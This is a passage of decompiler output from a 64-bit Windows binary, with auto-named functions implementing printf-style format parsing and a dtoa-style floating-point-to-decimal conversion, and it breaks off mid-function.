int FUN_1400042b0(uint param_1,FILE *param_2,int param_3,byte *param_4,ulonglong *param_5)

{
  int iVar1;
  longlong *plVar2;
  ulonglong uVar3;
  int extraout_EAX;
  int *piVar4;
  char *pcVar5;
  lconv *plVar6;
  longlong lVar7;
  size_t sVar8;
  uint uVar9;
  int iVar10;
  ulonglong uVar11;
  byte bVar12;
  ushort uVar13;
  uint uVar14;
  ulonglong *puVar15;
  undefined1 (*pauVar16) [10];
  byte *pbVar17;
  uint uVar18;
  ushort uVar19;
  uint *puVar20;
  int iVar21;
  wchar_t *_Str;
  byte *pbVar22;
  ulonglong local_c8;
  ushort uStack_c0;
  undefined1 local_a8 [3] [10];
  WCHAR local_8a;
  ulonglong local_88 [2];
  FILE *local_78;
  uint local_70;
  uint local_6c;
  uint auStack_68 [2];
  undefined2 local_60;
  int local_5c;
  WCHAR local_58;
  int local_54;
  int local_50;
  undefined4 local_4c;
  
  piVar4 = _errno();
  uVar18 = param_1 & 0x6000;
  local_50 = param_3;
  local_60 = 0;
  iVar1 = *piVar4;
  auStack_68[0] = 0xffffffff;
  auStack_68[1] = 0xfffffffd;
  local_58 = L'\0';
  uVar9 = (uint)(char)*param_4;
  local_6c = 0xffffffff;
  local_5c = 0;
  local_54 = 0;
  local_4c = 0xffffffff;
  if (uVar9 == 0) {
    return 0;
  }
  uVar14 = uVar9;
  local_78 = param_2;
  local_70 = uVar18;
LAB_140004389:
  iVar21 = local_54;
  pbVar22 = param_4 + 1;
  if (uVar9 == 0x25) {
    bVar12 = *pbVar22;
    local_6c = 0xffffffff;
    auStack_68[0] = 0xffffffff;
    if (bVar12 == 0) {
      return local_54;
    }
    iVar21 = 0;
    uVar9 = 0;
    pbVar17 = pbVar22;
    puVar20 = &local_6c;
    local_70 = uVar18;
    do {
      param_4 = pbVar17 + 1;
      iVar10 = (int)(char)bVar12;
      switch(bVar12) {
      case 0x20:
        if (uVar9 != 0) goto LAB_140004420;
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x40;
        break;
      default:
        if ((9 < (byte)(bVar12 - 0x30)) || (3 < uVar9)) {
LAB_1400045ea:
          FUN_1400027f0(0x25,&local_78);
          param_4 = pbVar22;
          goto LAB_140004376;
        }
        if (uVar9 == 0) {
          uVar9 = 1;
        }
        else {
LAB_140004acf:
          if (uVar9 == 2) {
            uVar9 = 3;
          }
        }
        if (puVar20 != (uint *)0x0) {
          if ((int)*puVar20 < 0) {
            bVar12 = pbVar17[1];
            *puVar20 = iVar10 - 0x30;
            break;
          }
          *puVar20 = iVar10 + -0x30 + *puVar20 * 10;
        }
LAB_140004420:
        bVar12 = pbVar17[1];
        break;
      case 0x23:
        if (uVar9 != 0) goto LAB_140004420;
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x800;
        break;
      case 0x25:
        goto switchD_1400043ca_caseD_25;
      case 0x27:
        if (uVar9 != 0) goto LAB_140004420;
        local_70 = local_70 | 0x1000;
        local_88[0] = local_88[0] & 0xffffffff00000000;
        plVar6 = localeconv();
        lVar7 = FUN_140007870(&local_8a,(byte *)plVar6->thousands_sep,0x10,(byte *)local_88);
        if (0 < (int)lVar7) {
          local_58 = local_8a;
        }
        bVar12 = pbVar17[1];
        local_5c = (int)lVar7;
        break;
      case 0x2a:
        if (puVar20 == (uint *)0x0) {
LAB_1400047c8:
          bVar12 = pbVar17[1];
          uVar9 = 4;
        }
        else if ((uVar9 & 0xfffffffd) == 0) {
          uVar11 = *param_5;
          param_5 = param_5 + 1;
          *puVar20 = (uint)uVar11;
          if ((int)(uint)uVar11 < 0) {
            if (uVar9 != 0) {
              bVar12 = pbVar17[1];
              puVar20 = (uint *)0x0;
              auStack_68[0] = 0xffffffff;
              uVar9 = 2;
              break;
            }
            local_70 = local_70 | 0x400;
            local_6c = -local_6c;
          }
          bVar12 = pbVar17[1];
          puVar20 = (uint *)0x0;
        }
        else {
          bVar12 = pbVar17[1];
          puVar20 = (uint *)0x0;
          uVar9 = 4;
        }
        break;
      case 0x2b:
        if (uVar9 != 0) goto LAB_140004420;
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x100;
        break;
      case 0x2d:
        if (uVar9 != 0) goto LAB_140004420;
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x400;
        break;
      case 0x2e:
        if (1 < uVar9) goto LAB_1400047c8;
        bVar12 = pbVar17[1];
        auStack_68[0] = 0;
        puVar20 = auStack_68;
        uVar9 = 2;
        break;
      case 0x30:
        if (uVar9 != 0) {
          if (uVar9 < 4) {
            iVar10 = 0x30;
            goto LAB_140004acf;
          }
          goto LAB_1400045ea;
        }
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x200;
        break;
      case 0x41:
        puVar15 = (ulonglong *)*param_5;
        if ((local_70 & 4) != 0) goto LAB_140004629;
LAB_140004802:
        uVar9 = (uint)puVar15;
        uVar14 = (uint)((ulonglong)puVar15 >> 0x20);
        if (-1 < (int)(0x7ff00000 - ((-uVar9 | uVar9) >> 0x1f | uVar14 & 0x7fffffff))) {
          local_c8 = SUB108((float10)(double)puVar15,0);
          uStack_c0 = (ushort)((unkuint10)(float10)(double)puVar15 >> 0x40);
          if ((short)uStack_c0 < 0) {
            local_70 = local_70 | 0x80;
          }
          if ((!((uVar14 & 0x7ff00000) != 0x7ff00000 ||
                (((ulonglong)puVar15 & 0xfffff00000000) != 0 || uVar9 != 0))) &&
             (!((((ulonglong)puVar15 & 0xfffff00000000) == 0 && uVar9 == 0) &&
               ((ulonglong)puVar15 & 0x7ff0000000000000) == 0))) {
            FUN_140002b90(uStack_c0 & 0x8000,0x1400093ea,&local_78);
            goto LAB_140004730;
          }
          uVar13 = uStack_c0 & 0x7fff;
          if ((uStack_c0 & 0x7fff) == 0) {
LAB_140004c34:
            if (local_c8 != 0) {
              uVar13 = 0xfc05;
            }
          }
          else {
            if (uVar13 < 0x3c01) {
              local_c8 = local_c8 >> ((byte)(0x3c01 - uVar13) & 0x3f);
              uVar13 = (0x3c01 - uVar13) + uVar13;
            }
            else if ((uStack_c0 & 0x7fff) == 0) goto LAB_140004c34;
            uVar13 = uVar13 + 0xc004;
          }
          local_c8 = local_c8 >> 3;
          goto LAB_140004a6f;
        }
LAB_140004adf:
        FUN_140002b90(0,0x1400093e6,&local_78);
        goto LAB_140004730;
      case 0x43:
        goto LAB_1400048a3;
      case 0x45:
        pauVar16 = (undefined1 (*) [10])*param_5;
        if ((local_70 & 4) != 0) goto LAB_140004778;
LAB_1400048d5:
        local_a8[0] = (undefined1  [10])(float10)(double)pauVar16;
        FUN_140003b10(local_a8,&local_78);
        goto LAB_140004730;
      case 0x46:
        pauVar16 = (undefined1 (*) [10])*param_5;
        if ((local_70 & 4) != 0) goto LAB_140004750;
LAB_1400048ff:
        local_a8[0] = (undefined1  [10])(float10)(double)pauVar16;
        FUN_140003bb0(local_a8,&local_78);
        goto LAB_140004730;
      case 0x47:
        pauVar16 = (undefined1 (*) [10])*param_5;
        if ((local_70 & 4) != 0) goto LAB_140004715;
LAB_140004929:
        local_a8[0] = (undefined1  [10])(float10)(double)pauVar16;
        FUN_140003c90(local_a8,&local_78);
        goto LAB_140004730;
      case 0x49:
        bVar12 = pbVar17[1];
        if (bVar12 == 0x36) {
          if (pbVar17[2] != 0x34) goto LAB_1400045ea;
          bVar12 = pbVar17[3];
          iVar21 = 3;
          param_4 = pbVar17 + 3;
          uVar9 = 4;
        }
        else if (bVar12 == 0x33) {
          if (pbVar17[2] != 0x32) goto LAB_1400045ea;
          bVar12 = pbVar17[3];
          iVar21 = 2;
          param_4 = pbVar17 + 3;
          uVar9 = 4;
        }
        else {
          iVar21 = 3;
          uVar9 = 4;
        }
        break;
      case 0x4c:
        bVar12 = pbVar17[1];
        local_70 = local_70 | 4;
        uVar9 = 4;
        break;
      case 0x53:
        goto LAB_140004a81;
      case 0x58:
      case 0x6f:
      case 0x75:
      case 0x78:
        local_70 = local_70 & 0xfffffeff;
        if (iVar21 == 3) {
          local_88[0] = *param_5;
        }
        else if (iVar21 == 2) {
          local_88[0] = (ulonglong)(uint)*param_5;
        }
        else {
          uVar9 = (uint)*param_5;
          local_88[0] = (ulonglong)(uVar9 & 0xffff);
          if (iVar21 != 1) {
            local_88[0] = (ulonglong)uVar9;
            if (iVar21 == 5) {
              local_88[0] = (ulonglong)(uVar9 & 0xff);
            }
          }
        }
        if (iVar10 == 0x75) {
          FUN_140003150(local_88[0],&local_78);
        }
        else {
          FUN_140002c30(iVar10,local_88[0],&local_78);
        }
        goto LAB_140004730;
      case 0x61:
        puVar15 = (ulonglong *)*param_5;
        uVar14 = local_70 | 0x20;
        uVar9 = local_70 & 4;
        local_70 = uVar14;
        if (uVar9 == 0) goto LAB_140004802;
LAB_140004629:
        local_c8 = *puVar15;
        uVar19 = (ushort)puVar15[1];
        uVar9 = (uint)(local_c8 >> 0x20) & 0x7fffffff | (uint)local_c8;
        if (0xfffe - ((-uVar9 | uVar9) >> 0x1f | (short)uVar19 * 2 & 0xffffU) >> 0x10 != 0)
        goto LAB_140004adf;
        if ((short)uVar19 < 0) {
          local_70 = local_70 | 0x80;
        }
        uVar13 = uVar19 & 0x7fff;
        if (((uint)puVar15[1] & 0x7fff) == 0) {
          if (local_c8 != 0) {
            uVar13 = 0xc002;
          }
        }
        else {
          if ((uVar13 == 0x7fff) && (uVar9 == 0)) {
            FUN_140002b90((int)(short)uVar19 & 0x8000,0x1400093ea,&local_78);
            goto LAB_140004730;
          }
          uVar13 = uVar13 + 0xc001;
        }
LAB_140004a6f:
        FUN_140003df0(local_c8,uVar13,&local_78);
        goto LAB_140004730;
      case 99:
        auStack_68[0] = 0xffffffff;
        if (iVar21 - 2U < 2) {
LAB_1400048a3:
          auStack_68[0] = 0xffffffff;
          local_88[0] = CONCAT62(local_88[0]._2_6_,(short)*param_5);
          FUN_140002850((longlong)local_88,1,&local_78);
          param_5 = param_5 + 1;
        }
        else {
          local_88[0] = CONCAT71(local_88[0]._1_7_,(char)*param_5);
          FUN_1400029f0((char *)local_88,1,&local_78);
          param_5 = param_5 + 1;
        }
        goto LAB_140004376;
      case 100:
      case 0x69:
        local_70 = local_70 | 0x80;
        if (iVar21 == 3) {
          uVar11 = *param_5;
        }
        else {
          uVar3 = *param_5;
          uVar11 = (longlong)(int)(uint)uVar3;
          if (iVar21 != 2) {
            if (iVar21 == 1) {
              uVar11 = (ulonglong)(short)uVar3;
            }
            else if (iVar21 == 5) {
              uVar11 = (longlong)(char)uVar3;
            }
          }
        }
        FUN_140003150(uVar11,&local_78);
        param_5 = param_5 + 1;
        goto LAB_140004376;
      case 0x65:
        pauVar16 = (undefined1 (*) [10])*param_5;
        uVar14 = local_70 | 0x20;
        uVar9 = local_70 & 4;
        local_70 = uVar14;
        if (uVar9 == 0) goto LAB_1400048d5;
LAB_140004778:
        local_a8[0] = *pauVar16;
        FUN_140003b10(local_a8,&local_78);
        goto LAB_140004730;
      case 0x66:
        pauVar16 = (undefined1 (*) [10])*param_5;
        uVar14 = local_70 | 0x20;
        uVar9 = local_70 & 4;
        local_70 = uVar14;
        if (uVar9 == 0) goto LAB_1400048ff;
LAB_140004750:
        local_a8[0] = *pauVar16;
        FUN_140003bb0(local_a8,&local_78);
        goto LAB_140004730;
      case 0x67:
        pauVar16 = (undefined1 (*) [10])*param_5;
        uVar14 = local_70 | 0x20;
        uVar9 = local_70 & 4;
        local_70 = uVar14;
        if (uVar9 == 0) goto LAB_140004929;
LAB_140004715:
        local_a8[0] = *pauVar16;
        FUN_140003c90(local_a8,&local_78);
        goto LAB_140004730;
      case 0x68:
        bVar12 = pbVar17[1];
        if (bVar12 == 0x68) {
          bVar12 = pbVar17[2];
          iVar21 = 5;
          param_4 = pbVar17 + 2;
          uVar9 = 4;
        }
        else {
          iVar21 = 1;
          uVar9 = 4;
        }
        break;
      case 0x6a:
      case 0x74:
      case 0x7a:
        bVar12 = pbVar17[1];
        iVar21 = 3;
        uVar9 = 4;
        break;
      case 0x6c:
        bVar12 = pbVar17[1];
        if (bVar12 == 0x6c) {
          bVar12 = pbVar17[2];
          iVar21 = 3;
          param_4 = pbVar17 + 2;
          uVar9 = 4;
        }
        else {
          iVar21 = 2;
          uVar9 = 4;
        }
        break;
      case 0x6d:
        pcVar5 = strerror(iVar1);
        FUN_140002b40(pcVar5,&local_78);
        goto LAB_140004376;
      case 0x6e:
        plVar2 = (longlong *)*param_5;
        if (iVar21 == 5) {
          *(char *)plVar2 = (char)local_54;
        }
        else if (iVar21 == 1) {
          *(short *)plVar2 = (short)local_54;
        }
        else if ((iVar21 == 2) || (iVar21 != 3)) {
          *(int *)plVar2 = local_54;
        }
        else {
          *plVar2 = (longlong)local_54;
        }
LAB_140004730:
        param_5 = param_5 + 1;
        goto LAB_140004376;
      case 0x70:
        if ((uVar9 == 0) && (local_70 == uVar18)) {
          auStack_68[0] = 0x10;
          local_70 = uVar18 | 0x200;
        }
        FUN_140002c30(0x78,*param_5,&local_78);
        param_5 = param_5 + 1;
        goto LAB_140004376;
      case 0x73:
        if (iVar21 - 2U < 2) {
LAB_140004a81:
          _Str = (wchar_t *)*param_5;
          if (_Str == (wchar_t *)0x0) {
            _Str = L"(null)";
          }
          if ((int)auStack_68[0] < 0) {
            sVar8 = wcslen(_Str);
            FUN_140002850((longlong)_Str,(int)sVar8,&local_78);
          }
          else {
            FUN_1400073b0((longlong)_Str,(longlong)(int)auStack_68[0]);
            FUN_140002850((longlong)_Str,extraout_EAX,&local_78);
          }
          param_5 = param_5 + 1;
        }
        else {
          FUN_140002b40((char *)*param_5,&local_78);
          param_5 = param_5 + 1;
        }
        goto LAB_140004376;
      }
      pbVar17 = param_4;
      if (bVar12 == 0) {
        return local_54;
      }
    } while( true );
  }
  if (((local_70 & 0x4000) != 0) || (local_54 < local_50)) {
    if ((local_70 & 0x2000) == 0) {
      *(char *)((longlong)&local_78->_ptr + (longlong)local_54) = (char)uVar14;
    }
    else {
      fputc(uVar9,local_78);
    }
  }
  local_54 = iVar21 + 1;
  param_4 = pbVar22;
  goto LAB_140004376;
switchD_1400043ca_caseD_25:
  FUN_1400027f0(0x25,&local_78);
LAB_140004376:
  uVar14 = (uint)*param_4;
  uVar9 = (uint)(char)*param_4;
  if (uVar9 == 0) {
    return local_54;
  }
  goto LAB_140004389;
}



int * FUN_140004cc0(int param_1)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  
  iVar3 = 0;
  if (0x1b < param_1) {
    iVar1 = 4;
    do {
      iVar1 = iVar1 * 2;
      iVar3 = iVar3 + 1;
    } while (iVar1 + 0x17 < param_1);
  }
  piVar2 = (int *)FUN_1400067e0(iVar3);
  *piVar2 = iVar3;
  return piVar2 + 1;
}



int * FUN_140004d00(char *param_1,undefined8 *param_2,int param_3)

{
  char cVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  int iVar5;
  
  if (param_3 < 0x1c) {
    iVar5 = 0;
  }
  else {
    iVar2 = 4;
    iVar5 = 0;
    do {
      iVar2 = iVar2 * 2;
      iVar5 = iVar5 + 1;
    } while (iVar2 + 0x17 < param_3);
  }
  piVar3 = (int *)FUN_1400067e0(iVar5);
  *piVar3 = iVar5;
  cVar1 = *param_1;
  *(char *)(piVar3 + 1) = cVar1;
  piVar4 = piVar3 + 1;
  while (cVar1 != '\0') {
    param_1 = param_1 + 1;
    cVar1 = *param_1;
    piVar4 = (int *)((longlong)piVar4 + 1);
    *(char *)piVar4 = cVar1;
  }
  if (param_2 != (undefined8 *)0x0) {
    *param_2 = piVar4;
  }
  return piVar3 + 1;
}



void FUN_140004d80(longlong param_1)

{
  *(ulonglong *)(param_1 + 4) =
       CONCAT44(1 << ((byte)*(undefined4 *)(param_1 + -4) & 0x1f),*(undefined4 *)(param_1 + -4));
  FUN_1400068e0((undefined8 *)(param_1 + -4));
  return;
}



int FUN_140004db0(longlong param_1,longlong param_2)

{
  uint *puVar1;
  uint *puVar2;
  uint uVar3;
  ulonglong uVar4;
  longlong lVar5;
  uint *puVar6;
  ulonglong uVar7;
  uint *puVar8;
  ulonglong uVar9;
  int iVar10;
  uint *puVar11;
  uint *puVar12;
  ulonglong uVar13;
  int local_4c;
  
  if (*(int *)(param_1 + 0x14) < *(int *)(param_2 + 0x14)) {
    return 0;
  }
  iVar10 = *(int *)(param_2 + 0x14) + -1;
  puVar6 = (uint *)(param_2 + 0x18);
  puVar1 = (uint *)(param_1 + 0x18);
  puVar2 = puVar6 + iVar10;
  puVar8 = puVar1 + iVar10;
  uVar9 = (ulonglong)*puVar8 / (ulonglong)(*puVar2 + 1);
  local_4c = (int)uVar9;
  if (*puVar2 + 1 <= *puVar8) {
    uVar13 = 0;
    uVar7 = 0;
    puVar11 = puVar1;
    puVar12 = puVar6;
    do {
      uVar3 = *puVar12;
      puVar12 = puVar12 + 1;
      uVar4 = uVar3 * uVar9 + uVar13;
      uVar13 = uVar4 >> 0x20;
      lVar5 = ((ulonglong)*puVar11 - (uVar4 & 0xffffffff)) - uVar7;
      *puVar11 = (uint)lVar5;
      uVar7 = (ulonglong)((uint)((ulonglong)lVar5 >> 0x20) & 1);
      puVar11 = puVar11 + 1;
    } while (puVar12 <= puVar2);
    if (*puVar8 == 0) {
      while ((puVar8 = puVar8 + -1, puVar1 < puVar8 && (*puVar8 == 0))) {
        iVar10 = iVar10 + -1;
      }
      *(int *)(param_1 + 0x14) = iVar10;
      uVar3 = FUN_140006f00(param_1,param_2);
      goto joined_r0x000140004e73;
    }
  }
  uVar3 = FUN_140006f00(param_1,param_2);
joined_r0x000140004e73:
  if (-1 < (int)uVar3) {
    uVar9 = 0;
    puVar8 = puVar1;
    do {
      uVar3 = *puVar6;
      puVar6 = puVar6 + 1;
      lVar5 = ((ulonglong)*puVar8 - (ulonglong)uVar3) - uVar9;
      *puVar8 = (uint)lVar5;
      uVar9 = (ulonglong)((uint)((ulonglong)lVar5 >> 0x20) & 1);
      puVar8 = puVar8 + 1;
    } while (puVar6 <= puVar2);
    puVar6 = puVar1 + iVar10;
    if (*puVar6 == 0) {
      while ((puVar6 = puVar6 + -1, puVar1 < puVar6 && (*puVar6 == 0))) {
        iVar10 = iVar10 + -1;
      }
      *(int *)(param_1 + 0x14) = iVar10;
      local_4c = local_4c + 1;
    }
    else {
      local_4c = local_4c + 1;
    }
  }
  return local_4c;
}



int * FUN_140004f30(int *param_1,int param_2,uint *param_3,uint *param_4,uint param_5,uint param_6,
                   uint *param_7,undefined8 *param_8)

{
  uint uVar1;
  bool bVar2;
  bool bVar3;
  bool bVar4;
  bool bVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  undefined8 *puVar10;
  uint *puVar11;
  longlong lVar12;
  int *piVar13;
  undefined8 *puVar14;
  undefined8 *puVar15;
  undefined8 *puVar16;
  undefined8 *puVar17;
  byte bVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  char *pcVar23;
  int iVar24;
  uint uVar25;
  uint uVar26;
  uint *puVar27;
  byte *pbVar28;
  byte *pbVar29;
  int iVar30;
  uint uVar31;
  longlong lVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  ulonglong uVar36;
  byte *pbVar37;
  double dVar38;
  double dVar39;
  double dVar40;
  double dVar41;
  uint local_d8;
  uint local_bc;
  byte *local_a8;
  uint local_80;
  uint local_7c;
  uint local_4c [3];
  
  uVar35 = *param_4;
  local_7c = param_6;
  *param_4 = uVar35 & 0xffffffcf;
  uVar6 = uVar35 & 7;
  if (uVar6 == 3) {
    iVar7 = 8;
    pcVar23 = "Infinity";
    *param_7 = 0xffff8000;
  }
  else {
    uVar8 = uVar35 & 4;
    if ((uVar35 & 4) == 0) {
      if (uVar6 != 0) {
        iVar7 = *param_1;
        iVar24 = 0x20;
        iVar19 = 0;
        if (0x20 < iVar7) {
          do {
            iVar24 = iVar24 * 2;
            iVar19 = iVar19 + 1;
          } while (iVar24 < iVar7);
        }
        puVar10 = (undefined8 *)FUN_1400067e0(iVar19);
        lVar32 = (longlong)(iVar7 + -1 >> 5);
        puVar11 = param_3;
        puVar27 = (uint *)(puVar10 + 3);
        do {
          uVar6 = *puVar11;
          puVar11 = puVar11 + 1;
          *puVar27 = uVar6;
          puVar27 = puVar27 + 1;
        } while (puVar11 <= param_3 + lVar32);
        lVar12 = lVar32 * 4 + 4;
        if ((longlong)(param_3 + lVar32) + 1U < (longlong)param_3 + 1U) {
          lVar12 = 4;
        }
        lVar32 = lVar12 + (longlong)puVar10;
        uVar36 = lVar12 >> 2;
LAB_14000503d:
        iVar24 = (int)uVar36;
        uVar6 = iVar24 - 1;
        uVar36 = (ulonglong)uVar6;
        if (*(int *)(lVar32 + 0x14) == 0) goto LAB_140005030;
        *(int *)((longlong)puVar10 + 0x14) = iVar24;
        puVar11 = (uint *)((longlong)puVar10 + (longlong)(int)uVar6 * 4 + 0x18);
        uVar6 = 0x1f;
        if (*puVar11 != 0) {
          for (; *puVar11 >> uVar6 == 0; uVar6 = uVar6 - 1) {
          }
        }
        iVar24 = iVar24 * 0x20 - (uVar6 ^ 0x1f);
        goto LAB_140005064;
      }
      goto LAB_140005218;
    }
    if (uVar6 != 4) {
      return (int *)0x0;
    }
    iVar7 = 3;
    pcVar23 = "NaN";
    *param_7 = 0xffff8000;
  }
  piVar13 = FUN_140004d00(pcVar23,param_8,iVar7);
  return piVar13;
LAB_140005030:
  lVar32 = lVar32 + -4;
  if (uVar6 == 0) goto LAB_140005280;
  goto LAB_14000503d;
code_r0x000140005531:
  bVar18 = (char)uVar22 + 1;
LAB_140005538:
  *pbVar28 = bVar18;
  local_7c = uVar31 + 1;
  uVar8 = 0x20;
  pbVar29 = local_a8;
  local_a8 = pbVar37;
  goto LAB_140005706;
code_r0x000140005a7f:
  puVar10 = FUN_140006950(puVar10,10,0);
  if (puVar15 == puVar14) {
    puVar15 = FUN_140006950(puVar15,10,0);
    puVar14 = puVar15;
  }
  else {
    puVar15 = FUN_140006950(puVar15,10,0);
    puVar14 = FUN_140006950(puVar14,10,0);
  }
  local_4c[0] = local_4c[0] + 1;
  pbVar28 = pbVar37;
  goto LAB_140005aca;
LAB_140005280:
  *(undefined4 *)((longlong)puVar10 + 0x14) = 0;
  iVar24 = 0;
LAB_140005064:
  local_4c[0] = FUN_140006660((longlong)puVar10);
  iVar19 = param_2;
  if (local_4c[0] != 0) {
    FUN_140006550((longlong)puVar10,local_4c[0]);
    iVar19 = param_2 + local_4c[0];
    iVar24 = iVar24 - local_4c[0];
  }
  if (*(int *)((longlong)puVar10 + 0x14) == 0) {
    FUN_1400068e0(puVar10);
LAB_140005218:
    *param_7 = 1;
    piVar13 = FUN_140004d00("0",param_8,1);
    return piVar13;
  }
  uVar36 = FUN_140007120((longlong)puVar10,(int *)local_4c);
  iVar30 = iVar19 + iVar24;
  iVar20 = iVar30 + -1;
  uVar6 = (uint)(uVar36 >> 0x20) & 0xfffff | 0x3ff00000;
  iVar21 = 1 - iVar30;
  if (-1 < iVar20) {
    iVar21 = iVar20;
  }
  dVar38 = ((double)(uVar36 & 0xffffffff | (ulonglong)uVar6 << 0x20) - 1.5) * 0.289529654602168 +
           0.1760912590558 + (double)iVar20 * 0.301029995663981;
  if (0 < iVar21 + -0x435) {
    dVar38 = dVar38 + (double)(iVar21 + -0x435) * 7e-17;
  }
  uVar33 = (uint)dVar38;
  if ((dVar38 < 0.0) && ((double)(int)uVar33 != dVar38)) {
    uVar33 = uVar33 - 1;
  }
  dVar38 = (double)(uVar36 & 0xffffffff | (ulonglong)(uVar6 + iVar20 * 0x100000) << 0x20);
  iVar20 = iVar24 - iVar20;
  uVar6 = iVar20 - 1;
  if (uVar33 < 0x17) {
    if (dVar38 < (double)(&DAT_140009620)[(int)uVar33]) {
      bVar4 = false;
      uVar33 = uVar33 - 1;
      goto LAB_1400052b7;
    }
    bVar4 = false;
    uVar25 = 0;
    if (iVar20 < 1) {
      uVar6 = 0;
      uVar25 = 1 - iVar20;
    }
LAB_1400051b8:
    uVar6 = uVar6 + uVar33;
    local_bc = 0;
    uVar34 = uVar33;
  }
  else {
    bVar4 = true;
LAB_1400052b7:
    uVar25 = 0;
    if ((int)uVar6 < 0) {
      uVar6 = 0;
      uVar25 = 1 - iVar20;
    }
    if (-1 < (int)uVar33) goto LAB_1400051b8;
    uVar25 = uVar25 - uVar33;
    local_bc = -uVar33;
    uVar34 = 0;
  }
  uVar26 = local_bc;
  uVar9 = uVar25;
  if (param_5 < 10) {
    if ((int)param_5 < 6) {
      bVar2 = iVar30 + 0x3fdU < 0x7f8;
      if (param_5 == 4) goto LAB_140005974;
      if (param_5 == 5) goto LAB_140005d8f;
      bVar5 = false;
      if (param_5 == 2) goto LAB_14000597b;
      if (param_5 == 3) goto LAB_140005350;
      goto LAB_140005570;
    }
    bVar2 = false;
    param_5 = param_5 - 4;
    if (param_5 == 4) {
LAB_140005974:
      bVar5 = true;
LAB_14000597b:
      local_4c[0] = 1;
      if (0 < (int)param_6) {
        local_4c[0] = param_6;
      }
      local_d8 = local_4c[0];
      local_7c = local_4c[0];
      uVar1 = local_4c[0];
    }
    else {
      if (param_5 == 5) {
LAB_140005d8f:
        bVar5 = true;
      }
      else {
        bVar5 = false;
        if (param_5 == 2) goto LAB_14000597b;
        param_5 = 3;
      }
LAB_140005350:
      uVar1 = uVar33 + param_6 + 1;
      local_4c[0] = 1;
      if (0 < (int)uVar1) {
        local_4c[0] = uVar1;
      }
      local_d8 = uVar33 + param_6;
    }
    local_a8 = (byte *)FUN_140004cc0(local_4c[0]);
    local_80 = param_1[3] - 1;
    if (local_80 != 0) goto LAB_14000539f;
LAB_1400053c4:
    bVar2 = (bool)(bVar2 & uVar1 < 0xf);
    if ((bVar2) && (!(uVar33 != 0 || local_80 != 0))) {
      local_4c[0] = 0;
      if ((bVar4) && (dVar38 < 1.0)) {
        if (uVar1 == 0) {
          dVar40 = dVar38 + dVar38 + 7.0;
          dVar40 = (double)((ulonglong)dVar40 & 0xffffffff |
                           (ulonglong)((int)((ulonglong)dVar40 >> 0x20) + 0xfcc00000) << 0x20);
          goto LAB_14000575f;
        }
        if (0 < (int)local_d8) {
          dVar39 = dVar38 * 10.0;
          uVar31 = 0xffffffff;
          dVar40 = dVar39 * 3.0 + 7.0;
          dVar40 = (double)((ulonglong)dVar40 & 0xffffffff |
                           (ulonglong)((int)((ulonglong)dVar40 >> 0x20) + 0xfcc00000) << 0x20);
          uVar35 = local_d8;
          goto LAB_14000544e;
        }
LAB_140005788:
        local_80 = 0;
        goto LAB_140005790;
      }
      dVar40 = dVar38 + dVar38 + 7.0;
      dVar40 = (double)((ulonglong)dVar40 & 0xffffffff |
                       (ulonglong)((int)((ulonglong)dVar40 >> 0x20) + 0xfcc00000) << 0x20);
      if (uVar1 != 0) {
        uVar31 = 0;
        uVar35 = uVar1;
        dVar39 = dVar38;
LAB_14000544e:
        if (bVar5) {
          pbVar28 = local_a8 + 1;
          dVar40 = 0.5 / (double)(&DAT_140009620)[(int)(uVar35 - 1)] - dVar40;
          *local_a8 = (char)(int)dVar39 + 0x30;
          dVar39 = dVar39 - (double)(int)dVar39;
          pbVar37 = pbVar28;
          if (dVar40 <= dVar39) {
            do {
              if (1.0 - dVar39 < dVar40) {
                uVar22 = (uint)pbVar37[-1];
                goto LAB_140005528;
              }
              local_4c[0] = local_4c[0] + 1;
              if ((int)uVar35 <= (int)local_4c[0]) goto LAB_140005788;
              pbVar28 = pbVar37 + 1;
              dVar40 = dVar40 * 10.0;
              iVar21 = (int)(dVar39 * 10.0);
              *pbVar37 = (char)iVar21 + 0x30;
              dVar39 = dVar39 * 10.0 - (double)iVar21;
              pbVar37 = pbVar28;
            } while (dVar40 <= dVar39);
          }
          uVar8 = (uint)NAN(dVar39);
          if (dVar39 != 0.0) {
            uVar8 = 1;
          }
          uVar8 = uVar8 << 4;
          local_7c = uVar31 + 1;
          pbVar29 = local_a8;
          local_a8 = pbVar28;
          goto LAB_140005706;
        }
        dVar40 = dVar40 * (double)(&DAT_140009620)[(int)(uVar35 - 1)];
        local_4c[0] = 1;
        pbVar28 = local_a8;
        dVar41 = dVar39;
        bVar5 = false;
        while( true ) {
          iVar7 = (int)dVar41;
          if (iVar7 != 0) {
            dVar41 = dVar41 - (double)iVar7;
            bVar5 = bVar2;
          }
          pbVar37 = pbVar28 + 1;
          uVar22 = iVar7 + 0x30;
          *pbVar28 = (byte)uVar22;
          if (local_4c[0] == uVar35) break;
          dVar41 = dVar41 * 10.0;
          local_4c[0] = local_4c[0] + 1;
          pbVar28 = pbVar37;
          bVar5 = bVar2;
        }
        if (!bVar5) {
          dVar41 = dVar39;
        }
        if (dVar40 + 0.5 < dVar41) {
LAB_140005528:
          do {
            pbVar28 = pbVar37 + -1;
            if ((char)uVar22 != '9') goto code_r0x000140005531;
            if (pbVar28 == local_a8) {
              uVar31 = uVar31 + 1;
              bVar18 = 0x31;
              goto LAB_140005538;
            }
            uVar22 = (uint)pbVar37[-2];
            pbVar37 = pbVar28;
          } while( true );
        }
        if (dVar41 < 0.5 - dVar40) {
          uVar8 = (uint)NAN(dVar41);
          if (dVar41 != 0.0) {
            uVar8 = 1;
          }
          uVar8 = uVar8 << 4;
LAB_140006360:
          do {
            pbVar28 = pbVar37;
            pbVar37 = pbVar28 + -1;
          } while (pbVar28[-1] == 0x30);
          local_7c = uVar31 + 1;
          pbVar29 = local_a8;
          local_a8 = pbVar28;
          goto LAB_140005706;
        }
        if ((-1 < iVar19) && (-1 < param_1[5])) {
          local_80 = 0;
          dVar40 = 1.0;
          goto LAB_140005e5c;
        }
        local_80 = 0;
        puVar14 = (undefined8 *)0x0;
        bVar2 = false;
        goto LAB_14000582e;
      }
LAB_14000575f:
      if (dVar40 < dVar38 - 5.0) {
